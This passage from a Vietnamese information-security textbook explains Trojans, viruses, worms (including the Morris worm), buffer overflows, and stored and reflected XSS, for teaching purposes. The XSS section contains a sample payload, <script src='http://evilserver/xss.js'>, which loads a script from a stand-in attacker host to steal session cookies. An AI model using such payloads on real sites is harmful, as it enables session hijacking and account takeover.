183 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội thập thông tin về tài khoản đăng nhập, … Một ví dụ khác về Trojan mà rất khó bị phát hiện đó là các trình biên dịch đã bị thay đổi để chèn các đoạn mã lệnh vào chương trình được biên dịch nhằm tạo ra backdoor trong chức năng login. Nhờ có backdoor này, kẻ tấn công có thể dễ dàng đăng nhập nhờ một account đặc biệt.
Điển tích: Con ngựa thành Trojan (còn có tên tiếng việt khác là Troia, Troy)
Con ngựa thành Trojan là con ngựa gỗ mà quân Hy Lạp đã sử dụng để chiến thắng quân Trojan trong cuộc chiến thành Trojan. Sau 10 năm chiến đấu ở thành
Trojan, quân Hy Lạp không thể chiến thắng quân Trojan bằng sức mạnh quân đội nên đã buộc phải làm theo kế của Odyssey là dỡ tàu ra và lấy gỗ để làm thành một con ngựa, sau đó giả vờ rút khỏi và chỉ để lại một người, người này có nhiệm vụ đánh lừa quân Trojan khiến họ tưởng rằng ngựa gỗ là món quà của quân Hy Lạp đền bù cho bức tượng Athena đã bị phá hủy. Thực chất trong con ngựa chứa đầy lính. Khi quân
Trojan no say sau bữa tiệc chiến thắng, quân Hy Lạp trong bụng ngựa đã xông ra đánh và mở cổng thành cho quân bên ngoài vào. Nhờ có ngựa gỗ mà quân Hy Lạp đã chiến thắng.
Nguồn: http://vi.wikipedia.org/wiki/
9.2 VIRUS MÁY TÍNH
9.2.1 Định nghĩa, cấu trúc và cách thức hoạt động
Virus máy tính (sau đây sẽ gọi tắt là virus) xuất hiện vào khoảng những năm
1980 và ngày nay đã trở thành một khái niệm quen thuộc với tất cả chúng ta. Virus là một mẩu phần mềm, có khả năng “tiêm nhiễm” vào các chương trình khác bằng cách thay đổi chương trình gốc. Việc thay đổi được thực hiện bằng cách “tiêm” vào chương trình gốc một bản copy của virus và bản copy này sau đó sẽ lây lan sang các chương trình khác. Đặc tính cơ bản nhất của virus là khả năng tự sao chép chính nó. Khi một máy tính bị nhiễm virus thực hiện một chương trình chưa bị nhiễm virus, một bản copy mới của virus sẽ được lây nhiễm sang chương trình được thực hiện. Virus không chỉ lây lan giữa các chương trình trong cùng một máy tính mà còn có thể lây lan từ máy tính này sang máy tính khác khi một chương trình bị nhiễm virus của máy tính này được sao chép sang một máy tính khác.
Cấu tạo của một virus máy tính có thể chia làm ba phần sau:
- Cơ chế lây nhiễm (infection mechanism): Là cơ chế giúp virus tự sao chép bản thân nó và lây nhiễm từ chương trình này sang chương trình khác.
- Kích hoạt (trigger): Là các sự kiện hoặc điều kiện xác định khi nào nội dung chính (payload) sẽ được kích hoạt.
- Nội dung chính (payload): Chính là phần thực hiện các hành động phá hoại của virus


## Trang 185
<a id="p185"></a>

Cơ sở An toàn Thông tin – 2014
184 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Vòng đời của một virus có thể được chia thành bốn pha như như sau:
- Pha tiềm tàng (dormant phase): Trong pha này, virus ở trạng thái ngủ, tức là không hoạt động gì cả
- Pha lây lan (propagation phase): Virus sao chép bản thân nó và “tiêm” bản sao đấy vào một chương trình khác hoặc vào một vị trí nào đó trên ổ đĩa. Thông thường, để tránh bị phát hiện bởi các phần mềm diệt virus, virus không sao chép nguyên bản mà sẽ chỉnh sửa đi một chút (ví dụ: đảo vị trí của các đoạn mã, mã hóa bằng các khóa khác nhau, …)
- Pha kích hoạt (trigger phase): Virus được kích hoạt (chuyển từ pha tiềm tàng sang pha hoạt động) khi thỏa mãn một điều kiện được định nghĩa trước hoặc khi có một sự kiện được định nghĩa trước xảy ra.
- Pha hoạt động (execution phase): Sau khi được kích hoạt, virus sẽ thực hiện hành động theo chủ ý của người tạo ra virus. Các hành động này thường mang tính phá hoại như: xóa tệp tin, dừng hệ thống, …
Để tránh việc lây nhiễm nhiều lần lên cùng một chương trình, trong đoạn mã của virus thường chứa một bộ phận được gọi là chữ ký (ví dụ: một chuỗi ký tự đặc biệt). Trong pha lây lan, virus sẽ kiểm tra sự tồn tại của chữ ký trong chương trình đích và sẽ chỉ thực hiện việc lây lan đối với những chương trình chưa có chữ ký.
9.2.1 Các loại virus
Hiện nay, chưa có một cách phân loại thống nhất cho các loại virus. Thông thường, người ta có thể phân loại virus theo đối tượng lây nhiễm, hoặc theo cách virus che giấu bản thân, … Dưới đây, sẽ trình bày phân loại theo đối tượng lây nhiễm của virus. Virus có thể phần làm ba loại như sau:
- Virus lây nhiễm qua boot sector: Loại virus này ký sinh trong các đĩa dùng để khởi động máy tính và nó được lây lan khi người dùng dùng đĩa bị nhiễm virus để khởi động máy tính.
- Virus lây nhiễm qua file: Loại virus này ký sinh trong các tệp tin hoạt động
(executable file). Nó thường được chèn vào đầu của các chương trình chủ. Khi chương trình chủ hoạt động thì đoạn mã của virus sẽ được gọi đến, sau khi đoạn mã của virus hoạt động xong chương trình chủ sẽ hoạt động bình thường. Chính vì thế, nêu thời gian hoạt động của đoạn mã virus không đáng kể thì người dùng sẽ rất khó phát hiện ra sự có mặt của virus.
- Macro virus: Lây nhiễm thông qua các đoạn mã macro. Loại virus này ký sinh trong các tệp tin cho phép chứa mã macro, ví dụ: tệp tin Microsoft word, Microsoft excel, ….


## Trang 186
<a id="p186"></a>

Cơ sở An toàn Thông tin – 2014
185 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
9.3 SÂU MÁY TÍNH (WORM)
9.3.1 Định nghĩa, cấu trúc và cách thức hoạt động
Sâu máy tính (sau đây sẽ gọi tắt là sâu) là một chương trình độc hại thuộc loại tồn tại độc lập, nghĩa là một chương trình hoàn chỉnh, có thể tự hoạt động mà không cần phải ký sinh trên một chương trình nào khác. Đây chính là điểm khác biệt cơ bản của sâu so với virus.
Sâu có khả năng tự sao chép chính bản thân nó và gửi bản sao từ máy tính đã bị lây nhiễm sang máy tính chưa bị lây nhiễm thông qua mạng máy tính. Như vậy, có thể thấy rằng, trong khi sự phá hoại gây ra bới virus hầu hết là bó hẹp trong phạm vi máy tính thì sự phá hoại gây ra bới sâu có thể ảnh hưởng tới toàn mạng, sự lan truyền của sâu có thể ảnh hưởng đến băng thông của mạng.
Sâu có thể dùng các phương pháp sau để lây lan:
- Thư điện tử (electronic mail): Sâu sử dụng thư điện tử để gửi một bản copy chính nó sang một máy tính khác. Khi thư điện tử chứa sâu được nhận hoặc được đọc, sâu sẽ tiêm nhiễm vào máy tính chứa thư điện tử đó.
- Điều khiển từ xa (remote execution): Sâu thực hiện các lệnh điều khiển từ xa (ssh, rsh, rexec, …) để thực hiện các chức năng của nó trên một máy tính khác.
- Đăng nhập từ xa (remote login): Sâu sử dụng chức năng đăng nhập từ xa để đăng nhập vào một máy tính khác và dùng các lệnh đề tạo một bản sao chép của nó lên máy tính đấy.
Cũng giống như virus, vòng đời của sâu gồm có bốn pha: pha tiềm tàng, pha lây
lan, pha kích hoạt, pha hoạt động. Pha lây lan được thực hiện như sau;
1. Tìm kiếm các máy tính kết nối với máy tính hiện tại. Thông thường việc tìm kiếm này được thực hiện bằng cách duyệt bảng chứa thông tin của các máy đang kết nối với máy hiện tại.
2. Xác lập kết nối với các máy tính tìm thấy ở bước 1.
3. Sao chép bản thân và tự cài đặt vào các máy tính được kết nối ở bước 2.
9.3.1 Sâu Morris
Sâu Morris được tạo ra bởi Robert Morris vào năm 1988, là sâu đầu tiên được coi là có sức ảnh hưởng lớn. Nó đã làm tê liệt hoạt động của một lượng lớn máy tính vào một số ngày vào năm 1988. Bản thân sâu Morris không thực hiện các hành động phá hoại trên máy tính bị nhiễm nhưng sự lây lan nhanh chóng của nó cùng với sự tái lây nhiễm nhiều lần trên cùng một máy tính đã làm cho một lượng lớn máy tính bị ngừng hoạt động.
Các lỗ hổng an ninh được lợi dụng để thực hiện việc lây lan sâu Morris gồm có:


## Trang 187
<a id="p187"></a>

Cơ sở An toàn Thông tin – 2014
186 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
- Lỗ hổng của phần mềm sendmail: Vào thời điểm khi sâu Morris được phát tán, phần mềm sendmail cho phép được gửi mail đến một máy khác với địa chỉ người nhận là một chương trình. Nếu chương trình sendmail của phía nhận đang chạy ở hệ debug thì khi nhận được một mail với địa chỉ người nhận là một chương trình, nó sẽ chạy chương trình đó với mã để chạy là phần nội dung của mail. Sâu Morris đã sử dụng lỗ hổng này và thực hiện cơ chế lây lan như sau:
o Kêt nối với máy tính đối tượng ở cổng 25 (cổng dành cho giao thức
SMTP), dùng lệnh DEBUG để bật chế độ debug.
o Chỉ định nơi nhận nội dung mail là shell (thay vì hòm thư (mail box) như thông thường).
o Nội dung mail là một đoạn mã C, đoạn mã này sẽ được chuyển cho shell và chuyển thành một tệp tin có thể chạy được.
o Tệp tin này được biên dịch và chạy. Khi chạy nó sẽ mở một kết nối đến máy tính đã gửi mail và copy chương trình sâu Morris từ máy tính gửi mail về máy tính nhận mail. Chương trình sâu Morris sau đấy sẽ được biên dịch, chạy và tiếp tục lây lan sang máy tính khác.
- Lỗi tràn bộ đệm trong trình chạy ngầm fingerd: Finger là một giao thức được sử dụng để thu thập thông tin của các người dùng khác. Finger hoạt động theo mô hình client-server. Máy khách sẽ thực hiện giao thức finger để gửi yêu cầu lên máy chủ, trong khi máy chủ sẽ chạy ngầm chương trình fingerd (fingerd daemon) để đáp ứng các yêu cầu từ phía máy khách. Vào thời điểm sâu Morris được phát tán, giao thức finger có lỗi tràn bộ đệm (lỗi này xuất phát từ lệnh gets được sử dụng trong giao thức finger). Morris đã lợi dụng lỗi tràn bộ đệm của giao thức finger để sao chép và lan truyền sâu Morris từ máy tính này sang máy tính khác.
- Đăng nhập từ xa dùng chương trình rsh: Sâu Morrish lợi dụng chương trình rsh để đăng nhập vào các máy tính ở xa như một user hợp lệ. Để làm được điều này, trước hết sâu Morris sẽ thực hiện phán đoán mật khẩu login bằng cách bẻ khóa các file chứa mật khẩu trên máy hiện tại và sử dụng mật khẩu này để login vào các máy khác với suy luận rằng người dùng thường sử dụng cùng một account để login vào các hệ thống khác nhau.
9.4 LỖI TRÀN BỘ ĐỆM (BUFFER OVERFLOW)
Trong phần 9.3.2 chúng ta có đề cập đến lỗi tràn bộ đệm được khai thác trong sâu Morris, vậy lỗi tràn bộ đệm là gì ?
Lỗi tràn bộ đệm là một điều kiện bất thường khi một tiến trình lưu dữ liệu vượt ra ngoài biên của một bộ nhớ đệm có chiều dài cố định. Lỗi tràn bộ đềm thường xảy ra khi việc kiểm tra biên của vùng nhớ đệm không được thực thi trước khi thực hiện lưu dữ liệu. Dữ liệu bị tràn sẽ ghi đè lên dữ liệu trong các vị trí bộ nhớ liền kề. Dữ liệu bị ghi đè có thể là dữ liệu của các vùng nhớ đệm khác, các biến hoặc quan trọng hơn là các dữ liệu điều khiển luồng chạy của chương trình. Kẻ tấn công thường khai thác lỗi


## Trang 188
<a id="p188"></a>

Cơ sở An toàn Thông tin – 2014
187 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội tràn bộ đệm để làm cho một chương trình đang chạy thực thi một đoạn mã được cung cấp. Sao đây là một mô tả tương đối tổng quan về về cơ chế này.
Bộ đệm (stack) là một vùng nhớ liên tục có kích thước giới hạn thường được dùng để lưu trữ các giá trị tạm thời của các chương trình con. Khi một chương trình mẹ
ABC gọi thực hiện một chương trình con abc, hệ điều hành sẽ cất địa chỉ quay lui (lệnh tiếp theo của chương trình ABC, ngay sau lời gọi abc) vào ngăn xếp hệ thống; sau đó các dữ liệu tạm thời của abc (tức là các biến nhớ cục bộ của nó) cũng được bố trí tiếp tục trên ngăn xếp này. Bản thân các tham số truyền từ ABC cho abc cũng sẽ được coi như các biến cục bộ ẩn và lưu giữ trên ngăn xếp này. Khi chương trình con abc kết thúc, hệ điều hành sẽ giải phóng phần bộ nhớ tạm lưu các biến cục bộ của nó, rồi lấy ra địa chỉ quay lui, và chuyển điểu khiển về cho đoạn mã lệnh xác định bởi địa chỉ này
(tức là lệnh thực thi tiếp theo trong ABC). Như vậy nếu như một trong các biến cục bộ mà bị “tràn”, tức là dữ liệu nhập vào đó lớn hơn dự kiến và tràn sang các địa chỉ bộ nhớ tiếp theo, thì có khả năng chính ô chứa địa chỉ quay lui nói trên có thể bị ghi đè. Từ đó hệ điều hành có thể chuyển điều khiển tới một đoạn mã lệnh khác (hoặc một đoạn dữ liệu bất kỳ), gây ra mất điều khiển hoặc sai hỏng.
Xem xét một ví dụ đơn giản sau về lỗi tràn bộ đệm:
void func(){
int m=1,n=2;
smt[126]; //cấp phát bộ nhớ độ dài 126 bytes trên bộ nhớ đệm cho biến a
printf(“enter a string\n”);
scanf(“%s”,smt); // sao chép giá trị của chuỗi ký tự nhập vào vùng nhớ đệm của biến a
}
Trong ví dụ trên đây, ta thấy rằng nếu người dùng nhập vào chuỗi ký tự
“XXX…XXX” (127 chữ X) thì chữ X sau cùng sẽ tràn ra khỏi vùng bộ nhớ đệm của biến smt.
Tiếp theo ta xét một đoạn chương trình chính sẽ thực hiện lời gọi hàm func nói trên.
int main(){
…
func();
int i = 7;
…
return 0;
}
Khi hàm main() thực hiện lệnh gọi hàm func(); trước khi mã lệnh func được thực hiện, hệ điều hành cất địa chỉ lệnh thực hiện tiếp theo (tức lệnh gán giá trị i=7) vào ngăn xếp. Giả sử địa chỉ bộ nhớ của lệnh gọi hàm func() là 0012340C và lệnh thực hiện lệnh i=7 là 00123411. Khi thực hiện lệnh gọi hàm func() thì tình trạng bộ nhớ đệm


## Trang 189
<a id="p189"></a>

Cơ sở An toàn Thông tin – 2014
188 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội sẽ như phản ánh ở hình vẽ dưới, trong đó địa chỉ quay về hàm main(), 00123411, sẽ được lưu vào vùng nhớ đệm ngay phía dưới phần bộ nhớ lưu biến smt của hàm func().
Vì vậy, khi thực hiện hàm scanf trong hàm func nếu người dùng nhập vào smt một chuỗi ký tự dài hơn 126 ký tự, thì các ký tự thừa sẽ đè lên địa chỉ quay về ô chứa giá trị
00123411 tạo thành một địa chỉ quay về mới. Kẻ tấn công có thể lựa chọn giá trị nhập vào sao cho địa chỉ quay về là theo ý của kẻ tấn công.
Cơ chế tổng quát này có thể bị lợi dụng bởi kẻ tấn công như sau. Kẻ địch sẽ cố tình tìm cách chiếm quyền điểu khiển, tức là làm cho hệ điều hành chuyển điều khiển đến một đoạn mã độc có sẵn trong bộ nhớ. Lỗi không kiểm soát bộ đệm (của một lập trình viên bất cẩn) có thể bị lợi dụng, kẻ địch sẽ tìm cách nhập dữ liệu sao đó để một biến cục bộ tràn vào ô nhớ chứa địa chỉ quay lui. Hơn nữa, giá trị ghi đè này là một địa chỉ tính toán trước. Chẳng hạn, hãy tưởng tượng, kẻ địch khôn ngoan có thể tìm cách đưa vào bộ nhớ một đoạn mã độc, ngụy trang như một đoạn dữ liệu (bộ nhớ dữ liệu có thể có những giá trị bất kỳ và bình thường không bao giờ có thể được thực hiện). Từ đó việc lợi dụng lỗi tràn bộ nhớ đệm đã tạo ra một cơ chế để kẻ tấn công có thể khéo léo khiến hệ điều hành chuyển điều khiển đến đoạn bố nhớ dữ liệu chứa mã độc nói trên!
Trên đây ta mới xem xét một ví dụ khá xưa cũ (trước đây từng tồn tại trong các trình hệ thống viết bằng ngôn ngữ C). Ngày nay các đoạn mã phạm lỗi cơ bản như vậy đa phần đã được sửa chữa, tuy nhiên nguyên lý cơ bản nói trên (về cơ chế khai thác) vấn đúng và được áp dụng trong những tình huống đa dạng và tinh vi hơn. Trong nhiều mô hình lập trình hiện đại với các các ngôn ngữ cao cấp, các con trỏ hàm (function pointer) và các xử lý ngoại lệ (exception handler) vẫn được sử dụng để xử lý mềm dẻo cho các tình huống đa dạng và sự cố bất thường. Vì vậy kẻ tấn công am hiểu các môi
Stack
smt
m n
1 2 “XXX…
int i = 7;
…
return 0;
00123411


![is-textbook trang 189](../assets/is-textbook/p0189.webp)


## Trang 190
<a id="p190"></a>

Cơ sở An toàn Thông tin – 2014
189 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội trường hiện đại này sẽ có khả năng lợi dụng tinh vi các lỗi tràn bộ đệm ở đây để tiêm các địa chỉ mã độc vào các địa chỉ xử lý đặc biệt nói trên, thông qua đó mà chiếm đẩy điều khiển về đoạn mã độc đã được bố trí đợi sẵn.
9.5 TỔNG QUAN VỀ AN TOÀN ỨNG DỤNG WEB
Sự phát triển mạnh mẽ của công nghệ thông tin và đặc biệt là sự bùng nổ của internet đã mang lại cho con người rất nhiều tiện ích mà ta không thể hình dung được cách đây 1 thập kỷ. Các hoạt động giao dịch trực tuyến như thương mại điện tử hay thanh toán trực tuyến ngày càng phổ biến. Các công ty lớn như Google, Facebook,
Ebay, Amazon, Yahoo… là các mô hình doanh nghiệp thành công nhờ vào chú trọng việc khai thác các lợi ích mà internet mang lại. Ở bất kỳ đâu, chỉ với một máy tính có nối mạng internet, khách hàng có thể thực hiện các giao dịch của mình một cách thuận tiện và nhanh chóng.
Hiện nay có rất nhiều công nghệ xây dựng các ứng dụng Web như J2EE của
SUN, ASP và ASP.NET của Microsoft hay PHP của cộng đồng mã nguồn mở. Các công nghệ này đều sử dụng mô hình 3 bên (three-tiers model) gồm: trình duyệt máy khách, máy chủ ứng dụng và máy chủ cơ sở dữ liệu (hình 9.1).
Hình 9.1: Mô hình Web 3 bên
Trong mô hình này, người sử dụng thông qua trình duyệt Web gửi yêu cầu đến ứng dụng Web, máy chủ ứng dụng Web sẽ xử lý yêu cầu này, truy vấn đến cơ sở dữ liệu và nhận kết quả trả về cho máy khách. Giả sử trong một ứng dụng internetbanking cho phép người dùng thực hiện chuyển khoản trực tuyến, người dùng sẽ đăng nhập vào hệ thống bằng cách điền vào tài khoản và mật khẩu trong khung đăng nhập, máy chủ ứng dụng nhận dữ liệu từ người dùng, từ dữ liệu này máy chủ sẽ thực hiện việc xử lý để hình thành câu truy vấn đến cơ sở dữ liệu, xác thực xem người dùng có hợp lệ hay không. Nếu như dữ liệu do người dùng cung cấp bị sửa đổi với ý đồ xấu, câu truy vấn cơ sở dữ liệu có thể bị thay đổi cấu trúc, từ đó kết quả trả về sẽ khác với ý muốn của người lập trình.
Có thể thấy việc xây dựng các trang Web động cho phép xây dựng câu truy vấn động từ đầu vào do người sử dụng cung cấp tiềm ẩn một nguy cơ mất an toàn cao nếu như không có một cơ chế kiểm tra dữ liệu đầu vào một cách chặt chẽ.


![is-textbook trang 190](../assets/is-textbook/p0190.webp)


## Trang 191
<a id="p191"></a>

Cơ sở An toàn Thông tin – 2014
190 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
9.5.1 Một số nguy cơ phổ biến đối với ứng dụng Web
Trong các phân tích và xếp hạng về các mối nguy cơ bị tấn công phổ biến đối với các ứng dụng Web, tấn công thuộc loại Cross-Site Scripting (XSS) là phổ biến nhất. Tuy nhiên, theo báo cáo an ninh toàn cầu năm 2011của Trustwave, tuy chỉ chiếm
7% trong số các cuộc tấn công trong năm 2010 nhưng SQL Injection vẫn đứng đầu về mức độ nguy hại (bảng 9.2). Thậm chí vào ngày 27/3/2011, trang chủ MySQL là
MySQL.com đã trở thành nạn nhân của SQL Injection. [5]
Xếp hạng Phương thức Tỉ lệ %
năm 2010
Thay đổi so
với năm 2009
1 SQL Injection 7% Không đổi
2 Logic Flaws 7% Không đổi
3 Authorization Bypass 5% Không đổi
4 Cross-site Scripting (XSS) 26%
5 Authentication Bypass 8% Không đổi
6 VulnerableThird-party
Software
3%
7 Session Handling 13%
8 Cross-site Request Forgery
(CSRF)
11% Không đổi
9 Verbose Errors 13%
10 Source Code Disclosure 7% Mới xuất hiện
Bảng 9.2: Bảng xếp hạng các phương pháp tấn công ứng dụng
(phỏng theo thống kê của Trustwave [4] )
Trong một báo cáo khác của dự án Web Hacking Incident Database năm 2011,
SQL Injection và XSS cũng đứng ở vị trí đầu tiên (hình 9.3).
9.5.2 Một số quan sát đối với đảm bảo an toàn trong cộng đồng xây dựng web tại Việt năm trong giai đoạn 2006-2010
Nhận thức chung của cộng đồng về an toàn thông tin còn thấp: Phảt triển Web là một trong những công việc khá phổ biến trong công nghiệp CNTT hiện nay. Do sự phát triển cao của các công nghệ hỗ trợ, một lập trình viên “mới ra lò” cũng có thể phát triển được một dịch vụ với nhiều tính năng không tầm thường trong một khoảng thời gian tương đối ngắn. Tuy nhiên, dù đảm bảo tốt phần tính năng nghiệp vụ, các LTV hầu hết còn hiểu biết khá ấu trĩ về ATTT, dễ dẫn tới những ngộ nhận và lỗi nghiêm trọng trong đảm bảo an toàn.


**Bảng (nhận dạng tự động):**

| Xếp hạng | Phương thức | Tỉ lệ % năm 2010 | Thay đổi so với năm 2009 |
|---|---|---|---|
| 1 | SQL Injection | 7% | Không đổi |
| 2 | Logic Flaws | 7% | Không đổi |
| 3 | Authorization Bypass | 5% | Không đổi |
| 4 | Cross-site Scripting (XSS) | 26% |  |
| 5 | Authentication Bypass | 8% | Không đổi |
| 6 | VulnerableThird-party Software | 3% |  |
| 7 | Session Handling | 13% |  |
| 8 | Cross-site Request Forgery (CSRF) | 11% | Không đổi |
| 9 | Verbose Errors | 13% |  |
| 10 | Source Code Disclosure | 7% | Mới xuất hiện |


![is-textbook trang 191](../assets/is-textbook/p0191.webp)


## Trang 192
<a id="p192"></a>

Cơ sở An toàn Thông tin – 2014
191 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Hình 9.3: Tỷ lệ phần trăm các loại tấn công vào ứng dụng Web năm 2010 [6]
Sự tận dụng công nghệ quá mới quá nhanh: Một trong những nguyên nhân lớn khác của các lỗi an toàn thông tin phổ biến trong ứng dụng Web là do sự lạm dụng thái quá các công nghệ công cụ Web đời mới. Các công nghệ mới phát triển rất nhanh để đáp ứng nóng sốt các nhu cầu mới của xã hội tiêu dùng hiện đại nên đã không tránh khỏi các lỗ hổng bảo mật phát sinh mới (và sau đó các hang phát hành lại phải đi vá liên tục).
Sức ép phải hoàn thành sản phẩm quá gấp và sự thiếu các hiểu biết đầy đủ về các giải pháp bảo mật có sẵn: Một trong những câu chuyện muôn thưở của ngành
CNTT là sự thúc ép phải đảm bảo yêu cầu tiến độ do hợp đồng qui định, do sự bức thiết của nhu cầu sản phẩm, thường là rất nóng. Cho nên các yêu cầu về đảm bảo an toàn thông tin thường không được đánh giá (cũng do không được thấu hiểu) và không được tôn trọng đúng mức.
Thiếu các giải pháp công cụ lập trình mềm dẻo về ATTT cho phát triển ứng dụng Web: Các giải pháp công cụ an toàn thông tin do các hãng đưa ra thường được lồng ghép trong các khung cảnh có sẵn của các nền móng công cụ phát triển. Vì vậy các công cụ này thực sự chưa có tính mềm dẻo cần thiết để có thể dễ dàng nhúng vào các dự án phảt triển Web một cách tiện lợi. Đây cũng có thể là lý do tại sao mà các công cụ lập trình về ATTT cho ứng dụng Web chưa được biết đến và ứng dụng nhiều.


![is-textbook trang 192](../assets/is-textbook/p0192.webp)


## Trang 193
<a id="p193"></a>

Cơ sở An toàn Thông tin – 2014
192 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
★
9.6 GIỚI THIỆU TẤN CÔNG CROSS-SITE SCRIPTING (XSS)
9.6.1. Khái niệm
Khi phân tích, thiết kế hệ thống Web, người phát triển không thể lường hết được các lỗ hổng mà ứng dụng Web đó đang gặp phải. Sự tồn tại các lỗ hổng đó có thể do nhiều nguyên nhân:
- Do người lập trình sơ ý tạo nên,
- Do trang web tải thông tin từ nhiều nguồn khác nhau mà không có cơ chế kiểm soát kỹ các đoạn mã được tải về
- Do người dùng nhập vào mà cơ chế kiểm soát đầu vào người dùng của trang web lại không được cài đặt tốt.
Như vậy, các đoạn mã độc có thể tồn tại ngay trong mã của ứng dụng Web hoặc được tiêm vào các trang được sinh ra tự động trong quá trình sử dụng của người dùng
(code injection - tiêm mã độc). Máy chủ ứng dụng Web lại coi như trang được sinh ra đó luôn là hợp lệ và không tiến hành kiểm tra xem có bị nhúng mã độc hay không. Qua đó, khi người dùng khác vào xem thông tin sẽ vô tình bị nhiễm mã độc và lại bắt đầu lây lan cho các người dùng khác (cross-site). Trong trường hợp các mã độc được nhúng vào là dạng script code (mã lệnh các ngôn ngữ bậc cao được nhúng vào chương trình
HTML) thì ta gọi đó là tấn công XSS (Cross-Site Scripting).
Định nghĩa tổng quan về tấn công kịch bản liên trang (Cross-Site Scripting – gọi tắt là XSS):
Cross-Site Scripting hay còn được gọi tắt là XSS là một kỹ thuật tấn công bằng cách chèn vào các website động (ASP, PHP, CGI, JSP…) những thẻ HTML hay những đoạn mã script nguy hiểm có thể gây nguy hại cho những người sử dụng khác. Trong đó, những đoạn mã nguy hiểm được chèn vào hầu hết được viết bằng các Client-Site
Script như JavaScript, Jscript, DHTML và cũng có thể là cả các thẻ HTML!
9.6.2 Phân loại
Tấn công XSS hiện tồn tại 2 hình thức là Stored XSS và Reflected XSS. Hiểu một cách đơn giản, Stored XSS là cách tấn công mà mã độc đã được lưu cất trên máy chủ web thông qua một cách nào đó (tiêm vào thông qua cơ chế nào đó); Reflected XSS là cơ chế tấn công sử dụng ứng dụng Web để truyền lại cho nạn nhân các mã độc hại. Ta sẽ xem xét kỹ 2 hình thức này để phân biệt sự khác nhau của chúng.
a) Stored XSS
Trong kiểu tấn công này, kẻ tấn công bắt buộc phải lưu trữ các mã độc hại của mình trên ứng dụng Web, có thể là trong cơ sở dữ liệu của người dùng. Như vậy đây là hình thức tấn công các ứng dụng Web mà ở đó cho phép kẻ tấn công có thể chèn một đoạn script nguy hiểm (thường là Javascript) vào ứng dụng Web thông qua một chức năng nào đó (ví dụ: viết lời bình, viết sổ guestbook, gửi bài, …) để từ đó khi các thành


## Trang 194
<a id="p194"></a>

Cơ sở An toàn Thông tin – 2014
193 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội viên khác truy cập website (có mã của kẻ tấn công gửi lên) sẽ bị dính mã độc từ website có chèn mã của kẻ tấn công đó Hình 9.4. Do các mã độc này thường được lưu lại trong CSDL của website nên được gọi với từ Stored.
Hình 9.4: Mô hình tấn công Stored XSS
Ví dụ: một website là một diễn đàn, nơi các thành viên có thể đưa các bài viết lên, và các bài viết này sẽ được hiển thị cho tất cả các thành viên còn lại xem. Website như thế có thể được các hacker sử dụng để thực hiện loại tấn công này. Kẻ tấn công viết một mẩu tin như Error! Reference source not found.và gửi lên website. Mẩu tin ày chứa một đoạn mã độc để ăn cắp cookie. Website này lại không có cơ chế kiểm tra thông tin người dùng tốt, đã chấp nhận lưu trữ mẩu tin này lại. Như vậy mẩu tin đã được lưu trữ trong CSDL của hacker, cũng là một người dùng của website đó. Khi một nạn nhân muốn đọc bài viết có chứa đoạn mã trên thì phải tải cả đoạn mã độc xuống trình duyệt của mình. Đoạn mã độc được chạy trên trình duyệt web của nạn nhân, nó sẽ gửi cookie của nạn nhân cho một máy chủ Web mà được kiểm soát bởi kẻ tấn công.
Trước tiên kẻ tấn công lưu bài viết chứa mã XSS trên diễn đàn. Nạn nhân đầu tiên đăng nhập vào diễn đàn và sẽ được xác định bởi một cookie mà được thiết lập trên trình duyệt. Nạn nhân sau đó có thể đọc bài viết của kẻ tấn công đã đăng các mã độc được gửi trả lại như một phần của bài viết và sau đó nó sẽ được dịch và chạy trên trình duyệt. Đoạn mã XSS sẽ gửi cookie của nạn nhân cho kể tấn công. Với session cookie của nạn nhân kẻ tấn công có thể giả danh nạn nhân trong diễn đàn này và có tất cả các quyền của nạn nhân.
b) Reflected XSS
Trong hình thức tấn công này, kẻ tấn công thường gắn thêm đoạn mã độc vào
URL của website và gửi đến nạn nhân, nếu nạn nhân truy cập URL đó thì sẽ bị dính mã độc. Mô hình tấn công Reflected XSS được thể hiện trong Hình 9.5


![is-textbook trang 194](../assets/is-textbook/p0194.webp)


## Trang 195
<a id="p195"></a>

Cơ sở An toàn Thông tin – 2014
194 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Hình 9.5: Mô hình tấn công Reflected XSS
Hình 9.6 : Ví dụ về tấn công Reflected XSS
Hình 9.5 và 9.6 minh họa cụ thể về tấn công này. Liên kết trên chứa mã HTML bao gồm một script để tấn công kẻ nhận email. Nếu nạn nhân nhấp chuột vào liên kết đó, do lỗ hổng trên ứng dụng, trình duyệt sẽ hiển thị trang vừa yêu cầu với thông tin truyền cho nó chứa trong liên kết (mycomment=<script src=’http://evilserver/xss.js’>
</script>). Thông tin này chứa đoạn mã độc và là một phần của trang web được gửi lại cho trình duyệt của người sử dụng nơi mà nó được biên dịch và chạy.
Trong ví dụ này, ta giả định rằng nạn nhân đầu tiên đăng nhập vào một ứng dụng Web có tồn tại lỗ hổng bảo mật (security vulnerability). Kẻ tấn công sẽ gửi cho nạn nhân một email hay một tin nhắn mà trong đó có chứa liên kết trên. Khi người sử dụng nhấn vào liên kết sẽ có một trang Web được gửi lại. Nếu trang web gửi lại được tạo ra bởi một ứng dụng Web có lỗ hổng bảo mật XSS thì trang web đó sẽ chứa đoạn mã HTML được truyền vào từ liên kết trên (<script src=’http://evilserver/xss.js’>
</script>).
Script sau đó được dịch và chạy bởi trình duyệt Web và cookie của người dùng sẽ được truyền đến trang web của kẻ tấn công. Một lần nữa, kẻ tấn công có thể sử dụng


![is-textbook trang 195](../assets/is-textbook/p0195.webp)


## Trang 196
<a id="p196"></a>

Cơ sở An toàn Thông tin – 2014
195 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Session Cookie của nạn nhân để giả mạo nạn nhân trong trang Web có lỗ hổng và có đủ những quyền của nạn nhân.
★
9.7 GIỚI THIỆU TẤN CÔNG SQL INJECTION
9.7.1 Khái niệm
